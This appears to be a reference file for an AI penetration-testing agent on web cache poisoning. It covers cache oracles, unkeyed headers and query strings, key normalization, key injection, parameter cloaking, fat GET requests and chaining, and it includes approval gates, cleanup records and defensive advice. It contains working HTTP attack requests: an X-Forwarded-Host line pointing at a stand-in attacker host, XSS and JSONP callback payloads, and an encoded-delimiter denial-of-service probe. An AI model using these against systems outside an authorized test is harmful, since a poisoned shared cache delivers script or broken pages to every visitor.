# Web Cache Poisoning

Get a shared cache to store a **harmful** response and serve it to other users. (Web cache *deception*, tricking a cache into storing another user's private response, is `web-config`'s path-confusion/WCD material.) Method:

1. **Find a cache oracle** — a cached endpoint you can read hit/miss on: `X-Cache: hit|miss`, `Age`,
   `CF-Cache-Status`, `X-Cache-Hits`, or response-time (miss slow, hit fast).
2. **Probe key handling** — determine which inputs are **keyed** (in the cache key) vs **unkeyed**
   (excluded). Automate with **Param Miner** (adds cache-busters to candidate headers/params and
   watches for hits despite value changes).
3. **Drive an unkeyed input to a harmful response**, then confirm a second (clean) request gets the
   poisoned entry.

## Cacheability, `Vary` and non-HTTP caches

Decide first whether a shared cache can hold the response at all (RFC 9111 §§3–4.1):
- **Not stored by a shared cache** when the response has `no-store` or `private`, or the request carried `Authorization` (unless the response allows it via `public`, `s-maxage` or `must-revalidate`), or nothing gives it a freshness lifetime. A `Set-Cookie` header does **not** by itself prevent caching: do not treat it as proof the entry is private, and do not rule a response out for it.
- **`Vary`** is how a request header enters the *secondary* cache key (§4.1): the cache stores variants per the named header values. A header is only "unkeyed" if this cache does not honor `Vary` for it (or `Vary` omits it). Observe it with the oracle (same URL, change the header, read hit/miss); do not assume from the response headers alone, since CDNs may ignore, normalise or add to `Vary`.
- Where a honored `Vary` names `User-Agent` or another header, an entry reaches only clients sending the same value. To reach a given user, learn theirs (an image on your listener inside content they view) and send it when poisoning, under the gate below.
- **Application-level and fragment caches** (template/object caches, framework page caches) have no HTTP key and may show no `Age`/`X-Cache`, and may sit behind the CDN. Recognise them by a reflected value that persists across distinct requests or clients while no HTTP cache signal appears. Proof limit: only claim poisoning when a second, clean request is served the stored value; a response no shared cache stored is reflection (see `web-xss`), not cache poisoning. A fragment is filled by whichever request arrives when it expires: repeat yours until your marker appears in responses to requests that never sent it, on other pages too. No buster isolates a fragment: it is live-key poisoning (gate below), with a harmless marker or a host you control.
- **Cache entanglement**: the key is computed from a parsed/normalised request (path, query, Host, delimiters) while the origin reads the raw one, so different-looking requests collide on one entry, at any layer from CDN to fragment cache. Probe each key transformation with the oracle (is the port, query string, one parameter, or URL-decoding stripped from the key?) before choosing a gadget. The sections below are those probes.

## Proving it safely — buster, gate, cleanup

Use a unique cache-buster you control, and verify that it creates a distinct cache entry
before poisoning it: a fresh query value is not isolation if the cache ignores that
parameter. If isolation cannot be established, treat the attempt as live-key poisoning.
Poisoning a live key needs an approved `state-change` gate whose `next_step` names the key
and its TTL, plus a `record_cleanup` row for the entry (`what` the key, `where` the cache,
`cleanup_kind: state-change`, `owner`, `removal` the purge or expiry at its TTL), resolved
once verified gone.

## Keyed vs unkeyed

The cache key is usually `method + Host + path (+ some params/headers)`. Anything **excluded** from the key but reflected or behaviour-changing poisons the shared entry. Classic case: an **unkeyed request header** (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`, `X-Original-URL`) reflected into content (an absolute asset URL, a redirect) and cached for everyone. An unkeyed **cookie** is the same input (a preference or host value written into a script string: `a"-alert(1)-"b`). Try headers in pairs: where `X-Forwarded-Scheme: http` or `X-Forwarded-Proto: http` alone only redirects to HTTPS, add `X-Forwarded-Host` and read whether the redirect goes to your host.
```http
GET / HTTP/1.1
Host: victim.com
X-Forwarded-Host: attacker.com      # unkeyed, reflected into a cached <script src>
```

## Unkeyed query / static masking

A cache that excludes the whole query string treats a dynamic page as static; every visitor to the path gets your payload:
```http
GET /?"><script>alert(1)</script> HTTP/1.1
Host: victim.com
```
Detect by adding a cache-buster in a *keyed* header (`Origin`, `Accept`, `Accept-Encoding`, a cookie: check which
one the oracle counts) and path-normalization probes (`//`, `/%2F`, Apache/Nginx/PHP/.NET-specific
normalizations) to force distinct entries while you test. A single excluded parameter (`utm_content` and other
analytics names) reflected into the page is the same flaw.

## Cache-key normalization

The key is computed on a **normalized** form (URL-decoded) but forwarded raw — or vice-versa — so two
semantically different requests collide on one key:
- **Encoded→stored XSS** — a victim's browser URL-encodes an XSS payload; the attacker sends it
  unencoded; normalization makes the keys equal, so the victim is served the cached XSS from a
  legitimate-looking URL. This upgrades "self/encoded/reflected XSS" into stored, cache-delivered XSS.
- **Encoded-delimiter DoS** — send `/%3fproduct=…` (encoded `?`) that the cache decodes to `?` (key =
  the legit path) but the origin forwards literally and rejects → a broken response cached against the
  real key (e.g. a poisoned software-update endpoint).

### Any response under a static asset's key

**Assumption:** a cache key names the resource the origin answered. Where the cache resolves
`..%2f` before keying but forwards the raw path, and the origin stops at a delimiter the cache
ignores, the two name different files.

**Signal:** a CDN that caches scripts by rule, plus a harmless-looking response you can shape: a
redirect built from `X-Forwarded-Host`, a self-only reflection. Delimiter and normalization probes:
`skill_ref('web-config', 'csp-cache')`.

**Test** (buster proven part of the key):
`GET /<shaped-path><delimiter>%2f%2e%2e%2f<asset.js>?cb=<random>` carrying your marker, then a
clean `GET /<asset.js>?cb=<random>`.

**Proof:** the clean request returns the marker with a cache hit.

**Not it:** the marker only in the first response; a hit on the long URL alone.

**Safety:** the target key is a real asset every visitor loads. Without an isolating buster this is
live-key poisoning: the gate and cleanup row above.

## Cache-key injection

Unescaped delimiters in cache-key *construction* let two different requests produce an identical key.
The attacker sets a header that lands inside the key string; the victim's crafted URL
reproduces the same key → the attacker-controlled response is served to the victim's URL. (Seen where
a key template like `${host}${uri}` or `…::origin=${header:origin}` lacks delimiter escaping.)

**Test:** ask the cache to print the key: Akamai answers `Pragma: akamai-x-get-cache-key, akamai-x-get-true-cache-key`
with `X-Cache-Key` and `X-True-Cache-Key`; on another cache try `Pragma: x-get-cache-key` once. Without a key in the
answer, infer its parts from hits. Put your payload in the keyed header (a CR/LF or script in an `Origin` the response echoes),
then write into the URL, inside an excluded parameter or past the delimiter, the text the key holds for that
request. Compare the two keys byte for byte: equal keys let a victim who follows the plain URL get the response
only your header produces.

## Parameter cloaking

Smuggle an **unkeyed** parameter into a **keyed** slot via parser quirks:
- **Stray-delimiter regex** — a Varnish/config regex that strips a param leaves a `?` behind:
  `?q=x?_=1&!&search=1`.
- **Vendor transform params** excluded from the key: `?x=1?akamai-transform=payload`.
- **Delimiter mismatch** — the origin treats `;` as a param separator the cache doesn't:
  `?callback=legit&utm_content=x;callback=alert(1)//` → the unkeyed `utm_content` carries a second
  `callback` value → JSONP XSS cached under the innocuous key.

## Fat GET

Caches that key on the query string but forward a **GET body** the origin honors: poison the *query*
value while the *body* overwrites it server-side, so the cache stores the query version and serves your
payload.
```http
GET /view?x=innocent HTTP/1.1
Host: victim.com
Content-Type: application/x-www-form-urlencoded
Content-Length: <length of the body>

x=<payload>
```
(Varnish without `builtin.vcl`, Cloudflare, Rack::Cache, Rails.)

## Unkeyed method

Some caches omit the HTTP method from the key → a cached `POST` response is later served to a `GET`:
```http
POST /view HTTP/1.1        # response cached, then served to GET /view
```

## Chaining, gadgets & defense

Gadgets that become mass-impact once cached: reflected XSS → stored/cache-delivered XSS, resource-file
(JS/CSS) reflection affecting **every** importing page, open redirect, JSONP/callback XSS, and
a host or URL from which a script fetches data (an inline config built from `X-Forwarded-Host`): serve that
file from your listener with `Access-Control-Allow-Origin: *` and a value for the DOM sink that reads it.
Where one entry is not enough, chain two: poison first the response of one state (a language, a variant), then `/`
with a redirect into that state, through an unkeyed `X-Original-URL: /<route>/<value>` (the app reads that header if a
nonsense path in it changes the answer to a `404`). Where the route sets a cookie and its response stays uncached, look
for a spelling the server answers with a redirect to the route (`/<route>\<value>`) and poison `/` with that redirect.
Show each half under its own buster; a redirect that drops the buster puts the joined chain on live keys: the gate
and cleanup row above. Feeders:
response splitting (`crlf-splitting.md`) and Host-header injection (`host-header.md`) both write into
caches; request smuggling + `HEAD` + cache (`request-smuggling.md` / `http2-smuggling.md`) mixes one
response's headers with another's body into the cache. Defense to recommend: rewrite the **request** to
match the key (never the key to match the request), disable GET request bodies, exclude nothing
reflected from the key, and patch "unexploitable" self/encoded/resource XSS as defense-in-depth.

## Next steps

- Poisoned entry delivers script → `skill_ref('web-xss', 'stored')` for cache-delivered XSS; when execution depends on a DOM sink, `skill_ref('web-client-side', 'xss-html-css')`.
- Private content cached for others (the sibling deception attack) → `skill_ref('web-config', 'csp-cache')`.
- Cache proxy/CDN rules explain the key handling → `skill_ref('web-config', 'infra-proxy')`.
- Poisoning arrives via smuggled or split responses → `references/request-smuggling.md`, `references/crlf-splitting.md`.
- Cache product and exact version identified → the `cve` helper (`cve-research`): the handler gives it the product/version and where it was read; other roles record the fingerprint and hand it back.
